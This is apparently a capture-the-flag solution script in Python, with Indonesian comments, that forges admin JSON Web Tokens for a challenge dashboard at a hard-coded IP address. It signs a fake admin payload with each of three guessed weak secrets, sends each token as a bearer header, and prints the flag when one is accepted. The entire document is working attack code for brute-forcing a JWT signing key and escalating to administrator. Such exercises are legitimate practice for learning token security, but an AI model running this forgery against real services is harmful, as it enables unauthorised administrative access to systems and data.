import jwt
import requests

url = "http://20.212.111.212:5001/challenge/4/dashboard"
keys = ["hunter2", "trustno1", "password123"]

# buat identitas palsu jadi admin
payload = {"user_id": 1, "username": "admin", "role": "admin"}

print("Mulai menerobos masuk ke Dashboard Admin...")

for key in keys:
    # Bikin token palsu pakai kunci yang lagi dicoba
    token = jwt.encode(payload, key, algorithm="HS256")
    headers = {"Authorization": f"Bearer {token}"}
    
    # Kirim ke server
    response = requests.get(url, headers=headers)
    
    # Kalau ketemu flag-nya, langsung print dan berhenti!
    if "UPI{" in response.text:
        print(f"\n[+] BERHASIL! Secret key yang benar adalah: '{key}'")
        print("\n--- INI FLAG KAMU ---")
        for line in response.text.split("\n"):
            if "UPI{" in line:
                # Bersihkan sisa-sisa HTML
                clean_flag = line.replace('<p>', '').replace('</p>', '').replace('<code>', '').replace('</code>', '').strip()
                print(clean_flag)
        print("---------------------")
        break
else:
    print("\n[-] Gagal! Flag-nya tidak ketemu pakai ketiga kunci tersebut.")